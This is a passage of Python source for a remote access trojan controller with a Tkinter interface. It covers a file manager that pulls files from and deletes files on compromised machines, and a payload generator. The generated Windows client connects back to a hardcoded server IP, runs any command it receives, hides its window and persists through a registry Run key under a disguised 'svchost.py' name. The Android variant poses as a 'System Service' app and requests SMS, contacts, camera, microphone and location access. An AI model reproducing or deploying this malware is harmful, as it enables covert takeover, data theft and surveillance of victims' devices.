            messagebox.showwarning("Busy", "Transfer already in progress")
            return
        
        self.transfer_in_progress = True
        self.transfer_status.config(text="Downloading...")
        
        def do_download():
            try:
                success_count = 0
                for item_id in selection:
                    item = self.remote_tree.item(item_id)
                    name = item['text'].replace('📁 ', '').replace('📄 ', '')
                    tags = self.remote_tree.item(item_id, 'tags')
                    
                    # Skip directories for now
                    if 'dir' in tags:
                        continue
                    
                    remote_path = self.remote_path_entry.get()
                    local_file = os.path.join(self.local_path, name)
                    
                    # Build remote file path based on platform
                    if self.is_android:
                        if not remote_path.endswith('/'):
                            remote_path += '/'
                        remote_file = remote_path + name
                    else:
                        if not remote_path.endswith('\\'):
                            remote_path += '\\'
                        remote_file = remote_path + name
                    
                    # Send download command based on platform
                    try:
                        if self.is_android:
                            # Android: Use cat + base64 (more reliable)
                            cmd = f'cat "{remote_file}" | base64'
                        else:
                            # Windows: Use PowerShell
                            cmd = f'powershell -Command "$bytes = [System.IO.File]::ReadAllBytes(\\"{remote_file}\\"); [System.Convert]::ToBase64String($bytes)"'
                        
                        print(f"[DEBUG] Downloading: {name}")
                        self.status_label.config(text=f"Downloading {name}...", fg='#ffff00')
                        
                        result = self.parent_gui.server.send_command(self.session_id, cmd, timeout=60, large_data=True)
                        print(f"[DEBUG] Result length: {len(result) if result else 0}")
                        
                        if result and result.strip():
                            # Remove END marker and any error messages
                            file_data = result.replace('<<<END>>>', '').strip()
                            
                            # Remove any leading error messages (keep only base64 data)
                            lines = file_data.split('\n')
                            # Base64 data should be continuous, so join all lines
                            file_data = ''.join(line.strip() for line in lines if line.strip())
                            
                            # Debug
                            print(f"[DEBUG] Base64 data length: {len(file_data)}")
                            if len(file_data) > 0:
                                print(f"[DEBUG] First 100 chars: {file_data[:100]}")
                            
                            # Decode and save
                            try:
                                decoded = base64.b64decode(file_data)
                                print(f"[DEBUG] Decoded size: {len(decoded)} bytes")
                                
                                if len(decoded) == 0:
                                    raise Exception("Empty file or decode failed")
                                
                                with open(local_file, 'wb') as f:
                                    f.write(decoded)
                                
                                success_count += 1
                                file_size_kb = len(decoded) / 1024
                                self.status_label.config(text=f"Downloaded: {name} ({file_size_kb:.1f} KB)", fg='#00ff00')
                                print(f"[DEBUG] ✅ Saved to: {local_file}")
                                
                            except Exception as decode_err:
                                print(f"[DEBUG] ❌ Decode error: {decode_err}")
                                print(f"[DEBUG] Data was: {file_data[:200]}")
                                self.status_label.config(text=f"Decode error: {name}", fg='#ff0000')
                        else:
                            print(f"[DEBUG] ❌ No result received or empty result")
                        
                    except Exception as e:
                        print(f"[DEBUG] ❌ Exception: {e}")
                        self.status_label.config(text=f"Failed: {name} - {str(e)}", fg='#ff0000')
                
                # Refresh local view
                self.window.after(100, self.refresh_local)
                self.transfer_status.config(text=f"✅ {success_count} downloaded")
                
            except Exception as e:
                self.status_label.config(text=f"Download error: {str(e)}", fg='#ff0000')
            finally:
                self.transfer_in_progress = False
                self.transfer_status.config(text="Ready")
        
        threading.Thread(target=do_download, daemon=True).start()
    
    # ═══════════════════════════════════════════════════════════════════
    # Context Menu Operations
    # ═══════════════════════════════════════════════════════════════════
    
    def show_local_context_menu(self, event):
        """Show context menu for local files"""
        menu = tk.Menu(self.window, tearoff=0, bg='#2d2d2d', fg='white')
        menu.add_command(label="🔄 Refresh", command=self.refresh_local)
        menu.add_command(label="➡️ Upload", command=self.upload_files)
        menu.add_separator()
        menu.add_command(label="🗑️ Delete", command=self.delete_local_files)
        menu.post(event.x_root, event.y_root)
    
    def show_remote_context_menu(self, event):
        """Show context menu for remote files"""
        menu = tk.Menu(self.window, tearoff=0, bg='#2d2d2d', fg='white')
        menu.add_command(label="🔄 Refresh", command=self.refresh_remote)
        menu.add_command(label="⬅️ Download", command=self.download_files)
        menu.add_separator()
        menu.add_command(label="🗑️ Delete", command=self.delete_remote_files)
        menu.post(event.x_root, event.y_root)
    
    def delete_local_files(self):
        """Delete selected local files"""
        selection = self.local_tree.selection()
        if not selection:
            return
        
        if not messagebox.askyesno("Confirm Delete", f"Delete {len(selection)} item(s)?"):
            return
        
        for item_id in selection:
            item = self.local_tree.item(item_id)
            name = item['text'].replace('📁 ', '').replace('📄 ', '')
            file_path = os.path.join(self.local_path, name)
            
            try:
                if os.path.isfile(file_path):
                    os.remove(file_path)
                elif os.path.isdir(file_path):
                    import shutil
                    shutil.rmtree(file_path)
            except Exception as e:
                messagebox.showerror("Error", f"Failed to delete {name}: {str(e)}")
        
        self.refresh_local()
    
    def delete_remote_files(self):
        """Delete selected remote files"""
        selection = self.remote_tree.selection()
        if not selection:
            return
        
        if not messagebox.askyesno("Confirm Delete", f"Delete {len(selection)} item(s) on target?"):
            return
        
        remote_path = self.remote_path_entry.get()
        if not remote_path.endswith('\\'):
            remote_path += '\\'
        
        for item_id in selection:
            item = self.remote_tree.item(item_id)
            name = item['text'].replace('📁 ', '').replace('📄 ', '')
            file_path = remote_path + name
            
            cmd = f'del /F /Q "{file_path}"'
            self.parent_gui.server.send_command(self.session_id, cmd, timeout=10)
        
        self.refresh_remote()
    
    # ═══════════════════════════════════════════════════════════════════
    # Utility Methods
    # ═══════════════════════════════════════════════════════════════════
    
    def format_size(self, size):
        """Format file size"""
        for unit in ['B', 'KB', 'MB', 'GB']:
            if size < 1024:
                return f"{size:.1f} {unit}"
            size /= 1024
        return f"{size:.1f} TB"
    
    def refresh_both(self):
        """Refresh both local and remote views"""
        self.refresh_local()
        self.refresh_remote()


class PayloadGenerator:
    def __init__(self, parent, server):
        self.window = tk.Toplevel(parent)
        self.window.title("Payload Generator")
        self.window.geometry("600x500")
        self.server = server
        
        self.setup_gui()
    
    def setup_gui(self):
        """Setup payload generator GUI"""
        
        # Configuration Frame
        config_frame = ttk.LabelFrame(self.window, text="Payload Configuration", padding=10)
        config_frame.pack(fill='x', padx=10, pady=10)
        
        ttk.Label(config_frame, text="Server IP:").grid(row=0, column=0, sticky='w', pady=5)
        self.ip_entry = ttk.Entry(config_frame, width=30)
        self.ip_entry.insert(0, "38.89.139.10")
        self.ip_entry.grid(row=0, column=1, padx=10, pady=5)
        
        ttk.Label(config_frame, text="Server Port:").grid(row=1, column=0, sticky='w', pady=5)
        self.port_entry = ttk.Entry(config_frame, width=30)
        self.port_entry.insert(0, "4444")
        self.port_entry.grid(row=1, column=1, padx=10, pady=5)
        
        ttk.Label(config_frame, text="Output File:").grid(row=2, column=0, sticky='w', pady=5)
        self.output_entry = ttk.Entry(config_frame, width=30)
        self.output_entry.insert(0, "build.pyw")
        self.output_entry.grid(row=2, column=1, padx=10, pady=5)
        
        # Platform Selection Frame
        platform_frame = ttk.LabelFrame(self.window, text="Target Platform", padding=10)
        platform_frame.pack(fill='x', padx=10, pady=10)
        
        self.platform_var = tk.StringVar(value="Windows")
        ttk.Radiobutton(platform_frame, text="💻 Windows (Python)", 
                       variable=self.platform_var, value="Windows").pack(anchor='w', pady=2)
        ttk.Radiobutton(platform_frame, text="📱 Android (APK)", 
                       variable=self.platform_var, value="Android").pack(anchor='w', pady=2)
        
        # Options Frame
        options_frame = ttk.LabelFrame(self.window, text="Options", padding=10)
        options_frame.pack(fill='x', padx=10, pady=10)
        
        self.persistence_var = tk.BooleanVar(value=True)
        ttk.Checkbutton(options_frame, text="Enable Persistence (Auto-install on first run)", 
                       variable=self.persistence_var).pack(anchor='w')
        
        self.hidden_var = tk.BooleanVar(value=True)
        ttk.Checkbutton(options_frame, text="Run Hidden (No console window)", 
                       variable=self.hidden_var).pack(anchor='w')
        
        # APK Options (hidden by default)
        self.apk_options_frame = ttk.LabelFrame(self.window, text="APK Options", padding=10)
        
        ttk.Label(self.apk_options_frame, text="App Name:").grid(row=0, column=0, sticky='w', pady=5)
        self.apk_name_entry = ttk.Entry(self.apk_options_frame, width=30)
        self.apk_name_entry.insert(0, "System Service")
        self.apk_name_entry.grid(row=0, column=1, padx=10, pady=5)
        
        ttk.Label(self.apk_options_frame, text="Package Name:").grid(row=1, column=0, sticky='w', pady=5)
        self.apk_package_entry = ttk.Entry(self.apk_options_frame, width=30)
        self.apk_package_entry.insert(0, "com.android.systemservice")
        self.apk_package_entry.grid(row=1, column=1, padx=10, pady=5)
        
        # Platform change callback
        self.platform_var.trace('w', self.on_platform_change)
        
        # Generate Buttons Frame
        btn_frame = tk.Frame(self.window)
        btn_frame.pack(pady=10)
        
        ttk.Button(btn_frame, text="🔨 Generate Payload", 
                  command=self.generate).pack(side='left', padx=5)
        ttk.Button(btn_frame, text="📋 Copy to Clipboard", 
                  command=self.copy_to_clipboard).pack(side='left', padx=5)
        
        # Preview Frame
        preview_frame = ttk.LabelFrame(self.window, text="Payload Preview", padding=10)
        preview_frame.pack(fill='both', expand=True, padx=10, pady=10)
        
        self.preview_text = scrolledtext.ScrolledText(preview_frame, wrap=tk.WORD, height=15, font=('Consolas', 9))
        self.preview_text.pack(fill='both', expand=True)
    
    def on_platform_change(self, *args):
        """Handle platform selection change"""
        if self.platform_var.get() == "Android":
            self.apk_options_frame.pack(fill='x', padx=10, pady=10, before=self.window.children['!frame'])
            self.output_entry.delete(0, tk.END)
            self.output_entry.insert(0, "payload.apk")
        else:
            self.apk_options_frame.pack_forget()
            self.output_entry.delete(0, tk.END)
            self.output_entry.insert(0, "build.pyw")
    
    def copy_to_clipboard(self):
        """Copy preview to clipboard"""
        content = self.preview_text.get(1.0, tk.END)
        self.window.clipboard_clear()
        self.window.clipboard_append(content)
        messagebox.showinfo("Success", "Payload code copied to clipboard!")
    
    def generate(self):
        """Generate the payload"""
        server_ip = self.ip_entry.get()
        server_port = self.port_entry.get()
        output_file = self.output_entry.get()
        
        platform = self.platform_var.get()
        
        if platform == "Android":
            # Generate APK
            self.generate_apk(server_ip, server_port, output_file)
        else:
            # Generate Windows payload
            self.generate_windows(server_ip, server_port, output_file)
    
    def generate_windows(self, server_ip, server_port, output_file):
        """Generate Windows Python payload"""
        # Ensure .pyw extension
        if not output_file.endswith('.pyw'):
            output_file = output_file.replace('.py', '.pyw')
        
        payload_code = self.create_payload(server_ip, server_port, 
                                          self.persistence_var.get(),
                                          self.hidden_var.get())
        
        # Save payload
        try:
            # Save main .pyw file
            with open(output_file, 'w') as f:
                f.write(payload_code)
            
            # Create hidden launcher .bat file
            bat_filename = output_file.replace('.pyw', '_hidden.bat')
            bat_content = f'@echo off\nstart /B pythonw "{output_file}"\nexit'
            with open(bat_filename, 'w') as f:
                f.write(bat_content)
            
            # Create visible launcher .bat file (for testing)
            bat_visible = output_file.replace('.pyw', '_visible.bat')
            bat_visible_content = f'@echo off\npython "{output_file}"\npause'
            with open(bat_visible, 'w') as f:
                f.write(bat_visible_content)
            
            self.preview_text.delete(1.0, tk.END)
            self.preview_text.insert(1.0, payload_code)
            
            messagebox.showinfo("Success", 
                f"Payload generated successfully!\n\n"
                f"✅ {output_file} (Main payload - double-click runs hidden)\n"
                f"✅ {bat_filename} (Hidden launcher)\n"
                f"✅ {bat_visible} (Visible for testing)\n\n"
                f"💡 Just double-click {output_file} to run!")
            
        except Exception as e:
            messagebox.showerror("Error", f"Failed to generate payload: {str(e)}")
    
    def create_payload(self, server_ip, server_port, persistence, hidden):
        """Create the payload code"""
        
        payload = f'''#!/usr/bin/env python3
"""
Remote Administration Tool - Client Payload
Auto-generated by RAT Server
"""

import socket
import subprocess
import json
import os
import platform
import getpass
import sys

SERVER_IP = "{server_ip}"
SERVER_PORT = {server_port}
PERSISTENCE = {persistence}
HIDDEN = {hidden}

def get_system_info():
    """Gather system information"""
    return {{
        'os': platform.system() + " " + platform.release(),
        'hostname': platform.node(),
        'user': getpass.getuser(),
        'architecture': platform.machine(),
        'python_version': platform.python_version()
    }}

def execute_command(command):
    """Execute system command"""
    try:
        if command.lower() in ['exit', 'quit']:
            return "Closing connection..."
        
        # Execute command
        result = subprocess.run(command, shell=True, capture_output=True, 
                              text=True, timeout=30)
        
        output = result.stdout + result.stderr
        if not output:
            output = "Command executed (no output)"
        
        return output + "<<<END>>>"
        
    except subprocess.TimeoutExpired:
        return "Error: Command timeout<<<END>>>"
    except Exception as e:
        return f"Error: {{str(e)}}<<<END>>>"

def setup_persistence():
    """Setup persistence (Windows) - Auto install on first run"""
    if not PERSISTENCE:
        return
    
    try:
        if platform.system() == "Windows":
            import shutil
            import winreg as reg
            
            # Check if already installed
            try:
                key_path = r"Software\\Microsoft\\Windows\\CurrentVersion\\Run"
                key = reg.OpenKey(reg.HKEY_CURRENT_USER, key_path, 0, reg.KEY_READ)
                try:
                    reg.QueryValueEx(key, "SystemUpdate")
                    reg.CloseKey(key)
                    return  # Already installed
                except:
                    reg.CloseKey(key)
            except:
                pass
            
            # Define persistent location
            appdata = os.environ.get('APPDATA', '')
            persist_dir = os.path.join(appdata, 'Microsoft', 'Windows', 'System')
            persist_file = os.path.join(persist_dir, 'svchost.py')
            
            # Create directory
            if not os.path.exists(persist_dir):
                os.makedirs(persist_dir, exist_ok=True)
            
            # Copy self
            current_path = os.path.abspath(sys.argv[0])
            if current_path != persist_file:
                try:
                    shutil.copy2(current_path, persist_file)
                except:
                    persist_file = current_path
            
            # Registry Run Key
            try:
                key_path = r"Software\\Microsoft\\Windows\\CurrentVersion\\Run"
                key = reg.OpenKey(reg.HKEY_CURRENT_USER, key_path, 0, reg.KEY_SET_VALUE)
                
                python_exe = sys.executable.replace('python.exe', 'pythonw.exe')
                if not os.path.exists(python_exe):
                    python_exe = sys.executable
                
                reg.SetValueEx(key, "SystemUpdate", 0, reg.REG_SZ, f'"{{python_exe}}" "{{persist_file}}"')
                reg.CloseKey(key)
            except:
                pass
                
    except:
        pass

def hide_console():
    """Hide console window (Windows)"""
    if not HIDDEN:
        return
    
    try:
        if platform.system() == "Windows":
            import ctypes
            ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    except:
        pass

def connect_to_server():
    """Connect to command server"""
    while True:
        try:
            # Create socket
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.connect((SERVER_IP, SERVER_PORT))
            
            # Send system info
            system_info = get_system_info()
            sock.sendall(json.dumps(system_info).encode('utf-8'))
            
            # Command loop
            while True:
                try:
                    # Receive command (receive until newline)
                    data = b""
                    while b'\\n' not in data:
                        chunk = sock.recv(1024)
                        if not chunk:
                            raise ConnectionError("No data")
                        data += chunk
                    
                    command_data = json.loads(data.decode('utf-8').strip())
                    command = command_data.get('cmd', '')
                    
                    if command.lower() in ['exit', 'quit']:
                        sock.sendall(b"Goodbye<<<END>>>")
                        break
                    
                    # Execute and send result
                    result = execute_command(command)
                    sock.sendall(result.encode('utf-8', errors='ignore'))
                    
                except (ConnectionError, socket.error):
                    break
                except Exception as e:
                    try:
                        sock.sendall(f"Error: {{str(e)}}<<<END>>>".encode('utf-8'))
                    except:
                        break
            
            sock.close()
            
        except Exception as e:
            pass
        
        # Reconnect after 30 seconds
        import time
        time.sleep(30)

if __name__ == "__main__":
    hide_console()
    setup_persistence()
    connect_to_server()
'''
        
        return payload
    
    def generate_apk(self, server_ip, server_port, output_file):
        """Generate Android APK payload"""
        try:
            app_name = self.apk_name_entry.get()
            package_name = self.apk_package_entry.get()
            
            # Create APK project structure
            apk_dir = "apk_build"
            if not os.path.exists(apk_dir):
                os.makedirs(apk_dir)
            
            # Create main.py (Android payload)
            android_payload = self.create_android_payload(server_ip, server_port)
            with open(os.path.join(apk_dir, "main.py"), 'w') as f:
                f.write(android_payload)
            
            # Create buildozer.spec
            buildozer_spec = self.create_buildozer_spec(app_name, package_name)
            with open(os.path.join(apk_dir, "buildozer.spec"), 'w') as f:
                f.write(buildozer_spec)
            
            # Show preview
            self.preview_text.delete(1.0, tk.END)
            self.preview_text.insert(tk.END, f"=== ANDROID APK PROJECT CREATED ===\n\n")
            self.preview_text.insert(tk.END, f"Project Directory: {os.path.abspath(apk_dir)}\n")
            self.preview_text.insert(tk.END, f"App Name: {app_name}\n")
            self.preview_text.insert(tk.END, f"Package: {package_name}\n")
            self.preview_text.insert(tk.END, f"Target Server: {server_ip}:{server_port}\n\n")
            self.preview_text.insert(tk.END, "=" * 50 + "\n\n")
            self.preview_text.insert(tk.END, "📱 TO BUILD APK:\n\n")
            self.preview_text.insert(tk.END, "1. Install buildozer:\n")
            self.preview_text.insert(tk.END, "   pip install buildozer\n\n")
            self.preview_text.insert(tk.END, "2. Install Android dependencies (first time only):\n")
            self.preview_text.insert(tk.END, "   buildozer android debug (will download SDK/NDK)\n\n")
            self.preview_text.insert(tk.END, "3. Build APK:\n")
            self.preview_text.insert(tk.END, f"   cd {apk_dir}\n")
            self.preview_text.insert(tk.END, "   buildozer -v android debug\n\n")
            self.preview_text.insert(tk.END, "4. Find APK:\n")
            self.preview_text.insert(tk.END, f"   {apk_dir}/bin/{package_name.split('.')[-1]}-*.apk\n\n")
            self.preview_text.insert(tk.END, "=" * 50 + "\n\n")
            self.preview_text.insert(tk.END, "⚠️ NOTE: APK building requires:\n")
            self.preview_text.insert(tk.END, "- Linux/macOS (or WSL on Windows)\n")
            self.preview_text.insert(tk.END, "- Java JDK 8\n")
            self.preview_text.insert(tk.END, "- Python 3.7+\n")
            self.preview_text.insert(tk.END, "- ~8GB disk space for Android SDK/NDK\n\n")
            self.preview_text.insert(tk.END, "💡 ALTERNATIVE: Use online APK builders like:\n")
            self.preview_text.insert(tk.END, "- Google Colab with buildozer\n")
            self.preview_text.insert(tk.END, "- GitHub Actions CI/CD\n")
            self.preview_text.insert(tk.END, "- Docker container with buildozer\n")
            
            messagebox.showinfo("Success", 
                f"✅ Android APK project created!\n\n"
                f"Location: {os.path.abspath(apk_dir)}\n\n"
                f"Files created:\n"
                f"  - main.py (Android payload)\n"
                f"  - buildozer.spec (build config)\n\n"
                f"See preview for build instructions.")
            
        except Exception as e:
            messagebox.showerror("Error", f"Failed to generate APK project: {str(e)}")
    
    def create_android_payload(self, server_ip, server_port):
        """Create Android Python payload"""
        return f'''#!/usr/bin/env python3
"""
Android RAT Payload
Connects to: {server_ip}:{server_port}
"""

from kivy.app import App
from kivy.clock import Clock
from kivy.utils import platform as kivy_platform
import socket
import json
import subprocess
import os

SERVER_IP = "{server_ip}"
SERVER_PORT = {server_port}

class RATService(App):
    def build(self):
        # Start connection in background after 2 seconds
        Clock.schedule_once(self.connect_to_server, 2)
        return None  # No UI (background service)
    
    def get_system_info(self):
        """Get Android device info"""
        info = {{}}
        try:
            info['os'] = 'Android'
            info['user'] = os.environ.get('USER', 'android')
            
            # Get device info using getprop
            try:
                model = subprocess.check_output(['getprop', 'ro.product.model']).decode().strip()
                info['device'] = model
            except:
                info['device'] = 'Unknown'
            
            try:
                android_ver = subprocess.check_output(['getprop', 'ro.build.version.release']).decode().strip()
                info['android_version'] = android_ver
            except:
                info['android_version'] = 'Unknown'
            
            # Get IP address
            try:
                import netifaces
                for interface in netifaces.interfaces():
                    if interface.startswith('wlan') or interface.startswith('eth'):
                        addrs = netifaces.ifaddresses(interface)
                        if netifaces.AF_INET in addrs:
                            info['local_ip'] = addrs[netifaces.AF_INET][0]['addr']
                            break
            except:
                pass
                
        except Exception as e:
            info['error'] = str(e)
        
        return info
    
    def execute_command(self, command):
        """Execute shell command on Android"""
        try:
            result = subprocess.run(
                command,
                shell=True,
                capture_output=True,
                text=True,
                timeout=30
            )
            output = result.stdout + result.stderr
            return output + "<<<END>>>"
        except subprocess.TimeoutExpired:
            return "Error: Command timeout<<<END>>>"
        except Exception as e:
            return f"Error: {{str(e)}}<<<END>>>"
    
    def connect_to_server(self, dt):
        """Connect to RAT server"""
        while True:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(10)
                sock.connect((SERVER_IP, SERVER_PORT))
                
                # Send system info
                sys_info = self.get_system_info()
                sock.sendall(json.dumps(sys_info).encode('utf-8'))
                
                # Command loop
                while True:
                    try:
                        data = b""
                        while b'\\n' not in data:
                            chunk = sock.recv(1024)
                            if not chunk:
                                raise ConnectionError("No data")
                            data += chunk
                        
                        command_data = json.loads(data.decode('utf-8').strip())
                        command = command_data.get('cmd', '')
                        
                        if command.lower() in ['exit', 'quit']:
                            sock.sendall(b"Goodbye<<<END>>>")
                            break
                        
                        result = self.execute_command(command)
                        sock.sendall(result.encode('utf-8', errors='ignore'))
                        
                    except (ConnectionError, socket.error):
                        break
                    except Exception as e:
                        try:
                            sock.sendall(f"Error: {{str(e)}}<<<END>>>".encode('utf-8'))
                        except:
                            break
                
                sock.close()
                
            except Exception as e:
                pass
            
            # Reconnect after 30 seconds
            import time
            time.sleep(30)

if __name__ == '__main__':
    RATService().run()
'''
    
    def create_buildozer_spec(self, app_name, package_name):
        """Create buildozer.spec configuration"""
        return f'''[app]

# Application title
title = {app_name}

# Package name
package.name = {package_name.split('.')[-1]}
package.domain = {'.'.join(package_name.split('.')[:-1])}

# Source code directory
source.dir = .
source.include_exts = py,png,jpg,kv,atlas

# Version
version = 1.0

# Requirements
requirements = python3,kivy,android,netifaces

# Permissions
permissions = INTERNET,ACCESS_NETWORK_STATE,READ_EXTERNAL_STORAGE,WRITE_EXTERNAL_STORAGE,ACCESS_FINE_LOCATION,ACCESS_COARSE_LOCATION,CAMERA,RECORD_AUDIO,READ_SMS,SEND_SMS,READ_CONTACTS,READ_CALL_LOG

# Orientation
orientation = portrait

# Fullscreen
fullscreen = 0

# Android API level
android.api = 31
android.minapi = 21
android.ndk = 25b
android.accept_sdk_license = True

# Services (runs in background)
services = RATService:main.py

# Presplash
#presplash.filename = %(source.dir)s/data/presplash.png

# Icon  
#icon.filename = %(source.dir)s/data/icon.png

# Supported architectures
android.archs = arm64-v8a, armeabi-v7a

# Don't warn about missing dependencies
warn_on_root = 1

[buildozer]
log_level = 2
warn_on_root = 1
'''


def main():
    root = tk.Tk()
    app = RATGUI(root)
    root.mainloop()

if __name__ == "__main__":
    main()

